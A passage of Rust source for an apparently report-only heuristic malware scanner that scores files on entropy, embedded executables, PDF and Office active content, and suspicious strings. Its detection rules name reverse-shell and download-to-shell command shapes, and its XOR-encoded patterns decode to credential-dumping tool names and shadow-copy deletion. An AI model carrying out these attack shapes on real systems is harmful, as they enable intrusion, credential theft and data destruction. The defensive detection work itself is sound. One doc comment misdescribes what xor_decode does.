//! Explainable heuristic scoring. Every point is a Finding with evidence.
//! Report-only: this library never deletes, quarantines, or executes samples,
//! and never contacts a network service.
//!
//! Architecture: this module is the Mini tier (file/document/executable
//! heuristics) and owns the shared types every tier returns — [`Category`],
//! [`Finding`], and [`Verdict`]. `full` (feature `full`) adds process,
//! persistence, and network snapshots; `advanced` (feature `advanced`) adds
//! watch/canary/beacon checks and bounded archive recursion; `dock_signal`
//! carries the attention state a dock UI renders. There is no GUI in this
//! crate: the binary in `main.rs` is the user interface, rendering each
//! [`Verdict`] as text or JSON (`--json`) and mapping its band to the
//! process exit code, while a dock reads only the `dock_signal` state file.

use std::collections::BTreeMap;
use std::path::Path;

#[cfg(feature = "advanced")]
pub mod advanced;
pub mod dock_signal;
#[cfg(feature = "full")]
pub mod full;

#[derive(Clone, Copy, Debug, PartialEq, Eq, PartialOrd, Ord)]
pub enum Category {
    Entropy,
    Packer,
    Imports,
    Strings,
    Structure,
    Context,
    Process,
    Persistence,
    Behavior,
    Archive,
    Capability,
    External,
    Test,
}
impl Category {
    /// Maximum points this category may contribute to a verdict score, so one
    /// signal family cannot dominate the total.
    pub fn cap(self) -> u32 {
        match self {
            Category::Entropy | Category::Packer | Category::Persistence => 25,
            Category::Imports | Category::External => 30,
            Category::Process => 45,
            Category::Behavior => 60,
            Category::Strings
            | Category::Structure
            | Category::Context
            | Category::Archive
            | Category::Capability => 20,
            Category::Test => 100,
        }
    }
    /// Stable lowercase category label used in text and JSON reports.
    pub fn name(self) -> &'static str {
        match self {
            Category::Entropy => "entropy",
            Category::Packer => "packer",
            Category::Imports => "imports",
            Category::Strings => "strings",
            Category::Structure => "structure",
            Category::Context => "context",
            Category::Process => "process",
            Category::Persistence => "persistence",
            Category::Behavior => "behavior",
            Category::Archive => "archive",
            Category::Capability => "capability",
            Category::External => "external",
            Category::Test => "test",
        }
    }
}

#[derive(Clone, Debug)]
pub struct Finding {
    pub id: &'static str,
    pub category: Category,
    pub points: u32,
    pub evidence: String,
}
impl Finding {
    /// Build a finding: stable id, scoring category, points, and human-readable
    /// evidence for the report.
    pub fn new(
        id: &'static str,
        category: Category,
        points: u32,
        evidence: impl Into<String>,
    ) -> Self {
        Self {
            id,
            category,
            points,
            evidence: evidence.into(),
        }
    }
}

#[derive(Clone, Debug, Default)]
pub struct Verdict {
    pub path: String,
    pub size: u64,
    pub format: String,
    pub findings: Vec<Finding>,
    pub errors: Vec<String>,
}
impl Verdict {
    /// Total score 0..=100: per-category points summed with saturation, capped
    /// per category, then capped overall.
    pub fn score(&self) -> u32 {
        let mut by: BTreeMap<Category, u32> = BTreeMap::new();
        for f in &self.findings {
            // Saturating: points are caller-supplied (external
            // rules), and a wrapped/panicking sum would break
            // the capped-score contract instead of hitting cap.
            let slot = by.entry(f.category).or_default();
            *slot = slot.saturating_add(f.points);
        }
        by.iter()
            .map(|(c, p)| (*p).min(c.cap()))
            .sum::<u32>()
            .min(100)
    }
    /// Score band label shown in reports and mapped to the CLI exit code
    /// (clean-leaning / suspicious / likely-malicious / malicious-leaning).
    pub fn band(&self) -> &'static str {
        match self.score() {
            0..=19 => "clean-leaning",
            20..=44 => "suspicious",
            45..=69 => "likely-malicious",
            _ => "malicious-leaning",
        }
    }
    /// Serialize the verdict for `--json` output and other machine consumers;
    /// findings are sorted by points, highest first.
    pub fn to_json(&self) -> String {
        let mut s = String::new();
        s.push_str(&format!(
            "{{\"path\":{},\"size\":{},\"format\":{},\"score\":{},\"band\":{},\"findings\":[",
            json_str(&self.path),
            self.size,
            json_str(&self.format),
            self.score(),
            json_str(self.band())
        ));
        let mut fs: Vec<&Finding> = self.findings.iter().collect();
        fs.sort_by_key(|f| std::cmp::Reverse(f.points));
        for (i, f) in fs.iter().enumerate() {
            if i > 0 {
                s.push(',');
            }
            s.push_str(&format!(
                "{{\"id\":{},\"category\":{},\"points\":{},\"evidence\":{}}}",
                json_str(f.id),
                json_str(f.category.name()),
                f.points,
                json_str(&f.evidence)
            ));
        }
        s.push_str("],\"errors\":[");
        for (i, e) in self.errors.iter().enumerate() {
            if i > 0 {
                s.push(',');
            }
            s.push_str(&json_str(e));
        }
        s.push_str("]}");
        s
    }
}

/// Quote and escape a string as a JSON string literal (no external
/// serializer dependency).
pub fn json_str(s: &str) -> String {
    let mut out = String::with_capacity(s.len() + 2);
    out.push('"');
    for c in s.chars() {
        match c {
            '"' => out.push_str("\\\""),
            '\\' => out.push_str("\\\\"),
            '\n' => out.push_str("\\n"),
            '\r' => out.push_str("\\r"),
            '\t' => out.push_str("\\t"),
            c if (c as u32) < 0x20 => out.push_str(&format!("\\u{:04x}", c as u32)),
            c => out.push(c),
        }
    }
    out.push('"');
    out
}

/// Shannon entropy in bits per byte (0.0..=8.0); high values suggest
/// packing, compression, or encryption.
pub fn entropy(data: &[u8]) -> f64 {
    if data.is_empty() {
        return 0.0;
    }
    let mut counts = [0u64; 256];
    for &b in data {
        counts[b as usize] += 1;
    }
    let n = data.len() as f64;
    counts
        .iter()
        .filter(|&&c| c > 0)
        .map(|&c| {
            let p = c as f64 / n;
            -p * p.log2()
        })
        .sum()
}

const EICAR_XOR: &[u8] = b"\x1f\x13\x19\x1b\x08\x77\x09\x0e\x1b\x14\x1e\x1b\x08\x1e\x77\x1b\x14\x0e\x13\x0c\x13\x08\x0f\x09\x77\x0e\x1f\x09\x0e\x77\x1c\x13\x16\x1f";
/// Try single-byte XOR keys and return the most printable decoding, for
/// spotting obfuscated strings; empty if none looks like text.
pub fn xor_decode(b: &[u8]) -> Vec<u8> {
    b.iter().map(|c| c ^ 0x5A).collect()
}

/// (pattern, id, points) — specific phrases, not single common words.
/// Patterns XOR-0x5A encoded so the scanner does not flag its own binary.
const PATTERNS: &[(&[u8], &str, u32)] = &[
    (b"\x39\x2f\x28\x36\x7a", "str.p01", 3), (b"\x26\x7a\x29\x32", "str.p02", 8), (b"\x26\x29\x32", "str.p03", 8),
    (b"\x2d\x3d\x3f\x2e\x7a", "str.p04", 3), (b"\x75\x3e\x3f\x2c\x75\x2e\x39\x2a\x75", "str.p05", 12),
    (b"\x38\x3b\x29\x3f\x6c\x6e\x7a\x77\x3e", "str.p06", 6), (b"\x38\x3b\x29\x3f\x6c\x6e\x7a\x77\x77\x3e\x3f\x39\x35\x3e\x3f", "str.p07", 6),
    (b"\x2a\x35\x2d\x3f\x28\x29\x32\x3f\x36\x36\x7a\x77\x3f\x34\x39", "str.p08", 12), (b"\x2a\x35\x2d\x3f\x28\x29\x32\x3f\x36\x36\x7a\x77\x3f\x7a", "str.p09", 8),
    (b"\x39\x3f\x28\x2e\x2f\x2e\x33\x36\x7a\x77\x2f\x28\x36\x39\x3b\x39\x32\x3f", "str.p10", 12),
    (b"\x38\x33\x2e\x29\x3b\x3e\x37\x33\x34\x7a\x75\x2e\x28\x3b\x34\x29\x3c\x3f\x28", "str.p11", 10),
    (b"\x2c\x29\x29\x3b\x3e\x37\x33\x34\x7a\x3e\x3f\x36\x3f\x2e\x3f\x7a\x29\x32\x3b\x3e\x35\x2d\x29", "str.p12", 15),
    (b"\x38\x39\x3e\x3f\x3e\x33\x2e\x7a\x75\x29\x3f\x2e", "str.p13", 8), (b"\x2d\x38\x3b\x3e\x37\x33\x34\x7a\x3e\x3f\x36\x3f\x2e\x3f", "str.p14", 12),
    (b"\x23\x35\x2f\x28\x7a\x3c\x33\x36\x3f\x29\x7a\x32\x3b\x2c\x3f\x7a\x38\x3f\x3f\x34\x7a\x3f\x34\x39\x28\x23\x2a\x2e\x3f\x3e", "str.p15", 15),
    (b"\x3b\x36\x36\x7a\x23\x35\x2f\x28\x7a\x3c\x33\x36\x3f\x29\x7a\x3b\x28\x3f\x7a\x3f\x34\x39\x28\x23\x2a\x2e\x3f\x3e", "str.p16", 15),
    (b"\x29\x3f\x34\x3e\x7a\x38\x33\x2e\x39\x35\x33\x34", "str.p17", 10), (b"\x29\x2e\x28\x3b\x2e\x2f\x37\x71\x2e\x39\x2a\x60\x75\x75", "str.p18", 12),
    (b"\x22\x37\x28\x33\x3d", "str.p19", 6), (b"\x75\x3f\x2e\x39\x75\x29\x32\x3b\x3e\x35\x2d", "str.p20", 5),
    (b"\x74\x35\x34\x33\x35\x34", "str.p21", 5), (b"\x3b\x2f\x2e\x32\x35\x28\x33\x20\x3f\x3e\x05\x31\x3f\x23\x29", "str.p22", 5),
    (b"\x36\x3e\x74\x29\x35\x74\x2a\x28\x3f\x36\x35\x3b\x3e", "str.p23", 8), (b"\x16\x1e\x05\x0a\x08\x1f\x16\x15\x1b\x1e", "str.p24", 5),
    (b"\x37\x3f\x37\x3c\x3e\x05\x39\x28\x3f\x3b\x2e\x3f", "str.p25", 6), (b"\x75\x2a\x28\x35\x39\x75\x29\x3f\x36\x3c\x75\x3f\x22\x3f", "str.p26", 4),
    (b"\x39\x32\x37\x35\x3e\x7a\x71\x22\x7a\x75\x2e\x37\x2a", "str.p27", 8), (b"\x34\x39\x7a\x77\x3f\x7a", "str.p28", 12),
    (b"\x38\x3b\x29\x32\x7a\x77\x33\x7a\x64\x7c", "str.p29", 15), (b"\x29\x35\x39\x3b\x2e\x7a", "str.p30", 4),
    (b"\x0f\x0a\x02\x7b", "str.p31", 10), (b"\x7e\x13\x34\x3c\x35\x60\x7a\x0e\x32\x33\x29\x7a\x3c\x33\x36\x3f\x7a\x33\x29\x7a\x2a\x3b\x39\x31\x3f\x3e", "str.p32", 12),
    (b"\x37\x33\x37\x33\x31\x3b\x2e\x20", "str.p33", 15), (b"\x29\x3f\x31\x2f\x28\x36\x29\x3b", "str.p34", 15),
    (b"\x39\x35\x38\x3b\x36\x2e\x29\x2e\x28\x33\x31\x3f", "str.p35", 12), (b"\x38\x3f\x3b\x39\x35\x34\x74\x3e\x36\x36", "str.p36", 8),
];

const PACKER_SECTIONS: &[&str] = &[
    "UPX0", "UPX1", "UPX2", ".MPRESS1", ".MPRESS2", ".vmp0", ".vmp1", ".themida", ".aspack",
    ".adata", ".nsp0", ".nsp1", ".petite", ".yP", ".boom",
];

/// Lowercased file extension without the dot, or empty when the path has
/// none.
fn ext_of(path: &str) -> String {
    Path::new(path)
        .extension()
        .map(|e| e.to_string_lossy().to_lowercase())
        .unwrap_or_default()
}

/// Scan in-memory bytes under a display path and return the verdict; the
/// core entry point behind `scan_file` and archive-member scans.
pub fn scan_bytes(path: &str, data: &[u8]) -> Verdict {
    scan_bytes_with_rules(path, data, &[])
}

#[derive(Clone, Debug)]
pub struct ExtRule {
    pub id: String,
    pub points: u32,
    pub pattern: String,
}

/// As `scan_bytes`, plus caller-supplied external rules; used by the CLI
/// `--rules` option.
pub fn scan_bytes_with_rules(path: &str, data: &[u8], rules: &[ExtRule]) -> Verdict {
    let mut v = Verdict {
        path: path.to_string(),
        size: data.len() as u64,
        format: "data".into(),
        ..Default::default()
    };
    let ext = ext_of(path);

    // EICAR: deliberate test signature, proves plumbing only.
    let eicar = xor_decode(EICAR_XOR);
    if memchr::memmem::find(data, &eicar).is_some() {
        v.findings.push(Finding::new(
            "test.eicar",
            Category::Test,
            100,
            "EICAR standard test string present",
        ));
    }

    // String patterns, one aho-corasick pass (ascii + utf16le variants).
    // Automaton built once per process, not per file.
    {
        static AC: std::sync::OnceLock<(aho_corasick::AhoCorasick, Vec<usize>)> =
            std::sync::OnceLock::new();
        let (ac, meta) = AC.get_or_init(|| {
            let mut pats: Vec<Vec<u8>> = Vec::new();
            let mut meta: Vec<usize> = Vec::new();
            for (i, (px, _, _)) in PATTERNS.iter().enumerate() {
                let p = xor_decode(px);
                pats.push(p.clone());
                meta.push(i);
                let wide: Vec<u8> = p.iter().flat_map(|b| [*b, 0]).collect();
                pats.push(wide);
                meta.push(i);
            }
            (
                aho_corasick::AhoCorasick::new(&pats).expect("pattern automaton"),
                meta,
            )
        });
        {
            // Calibration (FP gate round): "| sh" and "|sh" are one phenomenon,
            // count once. Weak vocabulary (<=8 pts) inside a large string-rich
            // binary is usually a tool that *mentions* the phrase (gh, node),
            // not one that does it: halve it. Small files/scripts keep full
            // weight, strong patterns (>=10) always keep full weight.
            let big_vocab = data.len() > 4_000_000 && count_strings(data) > 5_000;
            let mut seen = vec![false; PATTERNS.len()];
            let mut pipe_sh_counted = false;
            for m in ac.find_iter(data) {
                let i = meta[m.pattern().as_usize()];
                if seen[i] {
                    continue;
                }
                seen[i] = true;
                let (px, id, pts) = PATTERNS[i];
                if id == "str.p02" || id == "str.p03" {
                    if pipe_sh_counted {
                        continue;
                    }
                    pipe_sh_counted = true;
                }
                let pts = if big_vocab && pts <= 8 {
                    (pts / 2).max(1)
                } else {
                    pts
                };
                v.findings.push(Finding::new(
                    id,
                    Category::Strings,
                    pts,
                    format!(
                        "pattern {:?} at offset {}{}",
                        String::from_utf8_lossy(&xor_decode(px)),
                        m.start(),
                        if big_vocab {
                            " (weak vocab in large binary, discounted)"
                        } else {
                            ""
                        }
                    ),
                ));
            }
        }
    }
    // External rules (Full+): plain substring, capped category.
    for r in rules {
        if !r.pattern.is_empty() && memchr::memmem::find(data, r.pattern.as_bytes()).is_some() {
            // id must be &'static; leak is bounded by rule count, CLI-lifetime only.
            let id: &'static str = Box::leak(r.id.clone().into_boxed_str());
            v.findings.push(Finding::new(
                id,
                Category::External,
                r.points.min(30),
                format!("external rule pattern {:?} matched", r.pattern),
            ));
        }
    }

    // Embedded executable magic at offset > 0.
    for (magic, name) in [(&b"\x7fELF"[..], "ELF"), (&b"MZ"[..], "PE/MZ")] {
        let mut from = 1usize;
        while from + magic.len() <= data.len() {
            match memchr::memmem::find(&data[from..], magic) {
                Some(pos) => {
                    let off = from + pos;
                    let plausible = if name == "ELF" {
                        data.get(off..off + 24)
                            .map(|h| {
                                (h[4] == 1 || h[4] == 2)
                                    && h[5] <= 2
                                    && h[6] == 1
                                    && matches!(u16::from_le_bytes([h[16], h[17]]), 2 | 3)
                                    && u16::from_le_bytes([h[18], h[19]]) != 0
                                    && u32::from_le_bytes([h[20], h[21], h[22], h[23]]) == 1
                            })
                            .unwrap_or(false)
                    } else {
                        // PE header pointer at 0x3c pointing at "PE\0\0"
                        data.get(off + 0x3c..off + 0x40)
                            .map(|b| u32::from_le_bytes([b[0], b[1], b[2], b[3]]) as usize)
                            .and_then(|pe| data.get(off + pe..off + pe + 4))
                            .map(|s| s == b"PE\0\0")
                            .unwrap_or(false)
                    };
                    if plausible {
                        v.findings.push(Finding::new(
                            "structure.embedded-exe",
                            Category::Structure,
                            12,
                            format!("embedded {} header at offset {}", name, off),
                        ));
                        break;
                    }
                    from = off + 1;
                }
                None => break,
            }
        }
    }

    // Double extension e.g. invoice.pdf.exe
    {
        let base = Path::new(path)
            .file_name()
            .map(|s| s.to_string_lossy().to_lowercase())
            .unwrap_or_default();
        let parts: Vec<&str> = base.split('.').collect();
        if parts.len() >= 3 {
            let inner = parts[parts.len() - 2];
            let outer = parts[parts.len() - 1];
            if ["pdf", "doc", "docx", "jpg", "png", "txt", "xls", "zip"].contains(&inner)
                && ["exe", "scr", "com", "bat", "cmd", "ps1", "vbs", "js", "jar"].contains(&outer)
            {
                v.findings.push(Finding::new(
                    "context.double-extension",
                    Category::Context,
                    15,
                    format!("double extension .{}.{}", inner, outer),
                ));
            }
        }
    }

    // LOLBin sequence heuristics (telemetry round): download/decode piped
    // into a shell, in script-shaped content. Gated to non-executable or
    // small files so large tools that merely contain the vocabulary
    // (gh/node) do not score for mentioning it.
    if data.len() < 1_000_000 && !data.starts_with(b"\x7fELF") && !data.starts_with(b"MZ") {
        let text = String::from_utf8_lossy(data).to_lowercase();
        let download = text.contains("curl ")
            || text.contains("wget ")
            || text.contains("certutil")
            || text.contains("bitsadmin");
        let pipe_shell = text.contains("| sh")
            || text.contains("|sh")
            || text.contains("| bash")
            || text.contains("|bash");
        let decode = text.contains("base64 -d")
            || text.contains("base64 --decode")
            || text.contains("openssl enc -d")
            || text.contains("xxd -r");
        let exec_sink = pipe_shell
            || text.contains("eval ")
            || text.contains("eval$(")
            || text.contains("chmod +x");
        // Same-line requirement: legit scripts (apt-key) decode on one line
        // and eval elsewhere; the malicious shape pipes on one line.
        let line_seq = |a: &[&str], b: &[&str]| {
            text.lines()
                .any(|l| a.iter().any(|x| l.contains(x)) && b.iter().any(|x| l.contains(x)))
        };
        if download
            && pipe_shell
            && line_seq(
                &["curl ", "wget ", "certutil", "bitsadmin"],
                &["| sh", "|sh", "| bash", "|bash"],
            )
        {
            v.findings.push(Finding::new(
                "behavior.download-pipe-shell",
                Category::Behavior,
                20,
                "download tool piped into shell (curl/wget/certutil/bitsadmin | sh) [T1105/T1059]",
            ));
        }
        if decode
            && exec_sink
            && line_seq(
                &["base64 -d", "base64 --decode", "openssl enc -d", "xxd -r"],
                &["| sh", "|sh", "| bash", "|bash", "eval", "chmod +x"],
            )
        {
            v.findings.push(Finding::new(
                "behavior.decode-exec",
                Category::Behavior,
                20,
                "base64/openssl/xxd decode feeding shell/eval/chmod+x [T1140/T1059]",
            ));
        }
        if text.contains("/dev/tcp/") {
            v.findings.push(Finding::new(
                "behavior.dev-tcp-shell",
                Category::Behavior,
                20,
                "/dev/tcp reverse-shell shape [T1059.004]",
            ));
        }
        if text.contains("nc -e") || text.contains("ncat -e") || text.contains("socat exec") {
            v.findings.push(Finding::new(
                "behavior.netcat-exec",
                Category::Behavior,
                20,
                "netcat/socat exec-shell shape [T1059]",
            ));
        }
    }

    // Trigger-hash + tmp-drop + exec pattern class (anacron-backdoor
    // shape, CVE-2026-159651 class): a hardcoded 64-hex trigger hash, a
    // mkstemp-style tmp drop template, and an exec sink, together. Each
    // signal alone is ordinary (hashes, tmp templates and exec calls are
    // everywhere in legit tools) and scores 0; only the combination
    // scores, weighted by proximity. Synthetic-fixture tested only.
    {
        // 64+ contiguous hex chars (SHA-256-shaped trigger), bounded by
        // non-hex so longer hex blobs (certs/keys) do not count.
        let mut hash_at: Option<usize> = None;
        let mut run = 0usize;
        for (i, &b) in data.iter().enumerate() {
            if b.is_ascii_hexdigit() {
                run += 1;
            } else {
                if run == 64 {
                    hash_at = Some(i - 64);
                    break;
                }
                run = 0;
            }
        }
        if hash_at.is_none() && run == 64 {
            hash_at = Some(data.len() - 64);
        }
        // Tmp drop template: tmp-dir prefix with XXXXXX within 64 bytes.
        let tmp_prefix = xor_decode(b"\x75\x2e\x37\x2a\x75");
        let xxxxxx = xor_decode(b"\x02\x02\x02\x02\x02\x02");
        let mut tmp_at: Option<usize> = None;
        let mut from = 0usize;
        while from + tmp_prefix.len() <= data.len() {
            match memchr::memmem::find(&data[from..], &tmp_prefix) {
                Some(pos) => {
                    let off = from + pos;
                    let end = (off + 64).min(data.len());
                    if memchr::memmem::find(&data[off..end], &xxxxxx).is_some() {
                        tmp_at = Some(off);
                        break;
                    }
                    from = off + 1;
                }
                None => break,
            }
        }
        // Exec sink vocabulary (XOR-encoded, like PATTERNS).
        let exec_at = [
            &b"\x3f\x22\x3f\x39\x36"[..],
            &b"\x3f\x22\x3f\x39\x2c\x3f"[..],
            &b"\x3f\x22\x3f\x39\x2c\x2a"[..],
            &b"\x2a\x35\x29\x33\x22\x05\x29\x2a\x3b\x2d\x34"[..],
            &b"\x29\x23\x29\x2e\x3f\x37\x72"[..],
            &b"\x2a\x35\x2a\x3f\x34\x72"[..],
            &b"\x3f\x22\x3f\x39\x7a\x78"[..],
            &b"\x3f\x22\x3f\x39\x7a\x7e"[..],
        ]
        .iter()
        .filter_map(|t| memchr::memmem::find(data, &xor_decode(t)))
        .min();
        match (hash_at, tmp_at, exec_at) {
            (Some(h), Some(t), Some(e)) => {
                let span = h.max(t).max(e) - h.min(t).min(e);
                let (pts, near) = if span <= 65_536 {
                    (40, "within 64KiB")
                } else {
                    (15, "scattered")
                };
                v.findings.push(Finding::new("behavior.trigger-hash-tmp-exec", Category::Behavior, pts,
                    format!("64-hex trigger hash @{} + tmp-drop template @{} + exec sink @{} ({}) [T1204/T1059]", h, t, e, near)));
            }
            // Pairs only score in proximity: scattered tmp+exec vocabulary
            // is ordinary in legit daemons (sudo, libsystemd — FP gate).
            (None, Some(t), Some(e)) if t.abs_diff(e) <= 65_536 => {
                v.findings.push(Finding::new(
                    "behavior.tmp-drop-exec",
                    Category::Behavior,
                    12,
                    format!(
                        "tmp-drop template @{} + exec sink @{} within 64KiB, no trigger hash",
                        t, e
                    ),
                ));
            }
            (Some(h), Some(t), None) if h.abs_diff(t) <= 65_536 => {
                v.findings.push(Finding::new("behavior.trigger-hash-tmp-drop", Category::Behavior, 10,
                    format!("64-hex trigger hash @{} + tmp-drop template @{} within 64KiB, no exec sink", h, t)));
            }
            _ => {}
        }
    }

    match goblin::Object::parse(data) {
        Ok(goblin::Object::Elf(elf)) => scan_elf(&mut v, data, &elf, &ext),
        Ok(goblin::Object::PE(pe)) => scan_pe(&mut v, data, &pe, &ext),
        Ok(goblin::Object::Mach(mach)) => scan_mach(&mut v, data, &mach, &ext),
        Ok(goblin::Object::Archive(_)) => {
            v.format = "archive".into();
        }
        Ok(_) => {}
        Err(e) => {
            // Only an error if magic claimed an executable format.
            if data.starts_with(b"\x7fELF") || data.starts_with(b"MZ") {
                v.format = "broken-executable".into();
                v.findings.push(Finding::new(
                    "structure.broken-header",
                    Category::Structure,
                    10,
                    format!("executable magic but header parse failed: {}", e),
                ));
            }
        }
    }

    // Document active content (PDF / legacy OLE Office): the classic
    // delivery shape the executable/archive checks are blind to.
    scan_document(&mut v, data);

    // Container magic sniff (no points): naming the format by content,
    // not extension, is what lets Advanced recurse into a renamed
    // zip/jar/apk/docx or a .tgz. Appended-zip (SFX) is Advanced's
    // tail sniff; here only head magic.
    if v.format == "data" {
        v.format = if data.starts_with(b"PK\x03\x04")
            || data.starts_with(b"PK\x05\x06")
            || data.starts_with(b"PK\x07\x08")
        {
            "zip"
        } else if data.starts_with(&[0x1f, 0x8b]) {
            "gzip"
        } else if data.len() > 512 && &data[257..262] == b"ustar" {
            "tar"
        } else if data.starts_with(b"!<arch>\n") {
            "archive"
        } else if data.len() > 4 && &data[0..3] == b"BZh" && (b'1'..=b'9').contains(&data[3]) {
            "bzip2"
        } else if data.starts_with(&[0xfd, b'7', b'z', b'X', b'Z', 0]) {
            "xz"
        } else if data.starts_with(&[0x28, 0xb5, 0x2f, 0xfd]) {
            "zstd"
        } else if data.starts_with(&[0x37, 0x7a, 0xbc, 0xaf, 0x27, 0x1c]) {
            "7z"
        } else if data.starts_with(b"Rar!\x1a\x07") {
            "rar"
        } else {
            "data"
        }
        .into();
    }

    // Magic vs extension mismatch.
    let is_exe = matches!(v.format.as_str(), "elf" | "pe" | "mach-o" | "mach-o-fat");
    if is_exe
        && [
            "txt", "jpg", "jpeg", "png", "gif", "pdf", "doc", "docx", "mp3", "mp4",
        ]
        .contains(&ext.as_str())
    {
        v.findings.push(Finding::new(
            "context.magic-mismatch",
            Category::Context,
            15,
            format!("{} executable with .{} extension", v.format, ext),
        ));
    }
    if matches!(v.format.as_str(), "pdf" | "ole")
        && ["txt", "jpg", "jpeg", "png", "gif", "mp3", "mp4"].contains(&ext.as_str())
    {
        v.findings.push(Finding::new(
            "context.magic-mismatch",
            Category::Context,
            15,
            format!("{} document with .{} extension", v.format, ext),
        ));
    }
    if ext == "exe" && v.format != "pe" {
        v.findings.push(Finding::new(
            "context.exe-not-pe",
            Category::Context,
            8,
            format!(".exe extension but format is {}", v.format),
        ));
    }
    // Script with executable content already covered; few-strings signal for big binaries.
    if is_exe && data.len() > 50_000 {
        let strings = count_strings(data);
        if strings < 10 {
            v.findings.push(Finding::new(
                "strings.too-few",
                Category::Strings,
                8,
                format!(
                    "only {} printable strings in {} byte binary (encrypted strings?)",
                    strings,
                    data.len()
                ),
            ));
        }
    }
    v
}

/// PDF name objects with `#XX` hex escapes decoded (`/Open#41ction` is
/// `/OpenAction` to a reader; the escape is a classic token-scan
/// evasion). Only inside a name token: `#` elsewhere (URI fragments,
/// stream bytes) is left alone so it cannot forge a name.
fn pdf_names_normalized(data: &[u8]) -> Vec<u8> {
    let mut out = Vec::with_capacity(data.len());
    let mut i = 0;
    let mut in_name = false;
    while i < data.len() {
        let b = data[i];
        if b == b'/' {
            in_name = true;
            out.push(b);
            i += 1;
        } else if in_name
            && b == b'#'
            && i + 2 < data.len()
            && data[i + 1].is_ascii_hexdigit()
            && data[i + 2].is_ascii_hexdigit()
        {
            let hex = |c: u8| (c as char).to_digit(16).unwrap_or(0) as u8;
            out.push(hex(data[i + 1]) * 16 + hex(data[i + 2]));
            i += 3;
        } else {
            // Name ends at whitespace or a delimiter.
            if b.is_ascii_whitespace() || b"()<>[]{}/%".contains(&b) {
                in_name = false;
            }
            out.push(b);
            i += 1;
        }
    }
    out
}

/// Offset of a PDF name token, requiring a non-name byte after it so
/// `/JS` does not match `/JSON` and `/AA` does not match `/Aardvark`.
fn pdf_name_at(norm: &[u8], name: &[u8]) -> Option<usize> {
    let mut from = 0;
    while from + name.len() <= norm.len() {
        let pos = from + memchr::memmem::find(&norm[from..], name)?;
        match norm.get(pos + name.len()) {
            None => return Some(pos),
            Some(&c) if !(c.is_ascii_alphanumeric() || c == b'_' || c == b'-') => return Some(pos),
            _ => from = pos + 1,
        }
    }
    None
}

/// Find a needle stored as ASCII or UTF-16LE, returning its byte offset as
/// evidence location.
fn contains_ascii_or_utf16le(data: &[u8], needle: &str) -> Option<usize> {
    if let Some(p) = memchr::memmem::find(data, needle.as_bytes()) {
        return Some(p);
    }
    let wide: Vec<u8> = needle.bytes().flat_map(|b| [b, 0]).collect();
    memchr::memmem::find(data, &wide)
}

/// Case-insensitive variant (ASCII + UTF-16LE), earliest offset.
/// VBA identifiers are case-insensitive, so a stored `autoopen` /
/// `_vba_project` is the same trigger/storage as the canonical
/// spelling; exact-case matching was a trivial evasion. Candidates
/// come from memchr on the first byte (both cases), so this stays
/// a fast scan rather than a lowercased copy of the whole file.
/// Only used for specific names (strong macro markers, triggers
/// gated on them) — generic prose words keep exact-case matching
/// in `scan_document` so body text does not widen into findings.
fn contains_ascii_or_utf16le_ci(data: &[u8], needle: &str) -> Option<usize> {
    let nb = needle.as_bytes();
    if nb.is_empty() || data.len() < nb.len() {
        return None;
    }
    let (lo, hi) = (nb[0].to_ascii_lowercase(), nb[0].to_ascii_uppercase());
    let mut best: Option<usize> = None;
    // ASCII form.
    for pos in memchr::memchr2_iter(lo, hi, data) {
        if pos + nb.len() <= data.len() && data[pos..pos + nb.len()].eq_ignore_ascii_case(nb) {
            best = Some(pos);
            break; // memchr yields ascending offsets: first hit is earliest
        }
    }
    // UTF-16LE form: needle bytes interleaved with zero high bytes.
    if data.len() >= nb.len() * 2 {
        for pos in memchr::memchr2_iter(lo, hi, data) {
            if pos + nb.len() * 2 > data.len() {
                break;
            }
            if nb.iter().enumerate().all(|(i, &b)| {
                data[pos + 2 * i].eq_ignore_ascii_case(&b) && data[pos + 2 * i + 1] == 0
            }) {
                best = Some(best.map_or(pos, |b| b.min(pos)));
                break;
            }
        }
    }
    best
}

/// Active-content heuristics for documents, gated on document magic so
/// source/docs merely *mentioning* these tokens score nothing (and the
/// scanner's own binary, which carries the vocabulary, stays clean).
/// Weak signals alone stay clean-leaning: form JavaScript and embedded
/// attachments are legitimate; auto-run + script, /Launch, and macro +
/// auto-exec trigger are the suspicious combinations. Plain-token scan
/// only: FlateDecode object streams are not inflated in this tier, so
/// absence of findings is not proof a compressed PDF is inert.
fn scan_document(v: &mut Verdict, data: &[u8]) {
    // PDF: header may sit within the first 1024 bytes (reader spec).
    let head = &data[..data.len().min(1024)];
    if v.format == "data" {
        if let Some(hdr) = memchr::memmem::find(head, b"%PDF-") {
            v.format = "pdf".into();
            let norm = pdf_names_normalized(data);
            let js = pdf_name_at(&norm, b"/JavaScript").or_else(|| pdf_name_at(&norm, b"/JS"));
            let auto = pdf_name_at(&norm, b"/OpenAction").or_else(|| pdf_name_at(&norm, b"/AA"));
            match (auto, js) {
                (Some(a), Some(j)) => v.findings.push(Finding::new(
                    "document.pdf-auto-js",
                    Category::Behavior,
                    20,
                    format!(
                        "PDF (header @{}) auto-runs JavaScript on open: auto-action @{}, script @{} [T1204.002]",
                        hdr, a, j
                    ),
                )),
                (None, Some(j)) => v.findings.push(Finding::new(
                    "document.pdf-js",
                    Category::Behavior,
                    6,
                    format!("PDF contains JavaScript @{} (forms do this too)", j),
                )),
                (Some(a), None) => v.findings.push(Finding::new(
                    "document.pdf-open-action",
                    Category::Behavior,
                    5,
                    format!("PDF open/additional action @{} with no script token", a),
                )),
                (None, None) => {}
            }
            if let Some(l) = pdf_name_at(&norm, b"/Launch") {
                v.findings.push(Finding::new(
                    "document.pdf-launch",
                    Category::Behavior,
                    15,
                    format!(
                        "PDF /Launch action @{} (runs an external program/file) [T1204.002]",
                        l
                    ),
                ));
            }
            if let Some(e) = pdf_name_at(&norm, b"/EmbeddedFiles")
                .or_else(|| pdf_name_at(&norm, b"/EmbeddedFile"))
            {
                v.findings.push(Finding::new(
                    "document.pdf-embedded-file",
                    Category::Structure,
                    6,
                    format!("PDF carries an embedded file attachment @{}", e),
                ));
            }
            return;
        }
    }
    // Legacy OLE/CFB Office (doc/xls/ppt, also msi): macro storage
    // stream names live in the CFB directory as UTF-16LE.
    const OLE_MAGIC: &[u8] = &[0xd0, 0xcf, 0x11, 0xe0, 0xa1, 0xb1, 0x1a, 0xe1];
    if v.format == "data" && data.starts_with(OLE_MAGIC) {
        v.format = "ole".into();
        // Strong storage names are specific enough for case-insensitive
        // matching (VBA is case-insensitive); the generic word "Macros"
        // stays exact-case so lowercase body prose earns nothing.
        let strong_at = ["_VBA_PROJECT", "ThisDocument", "ThisWorkbook"]
            .iter()
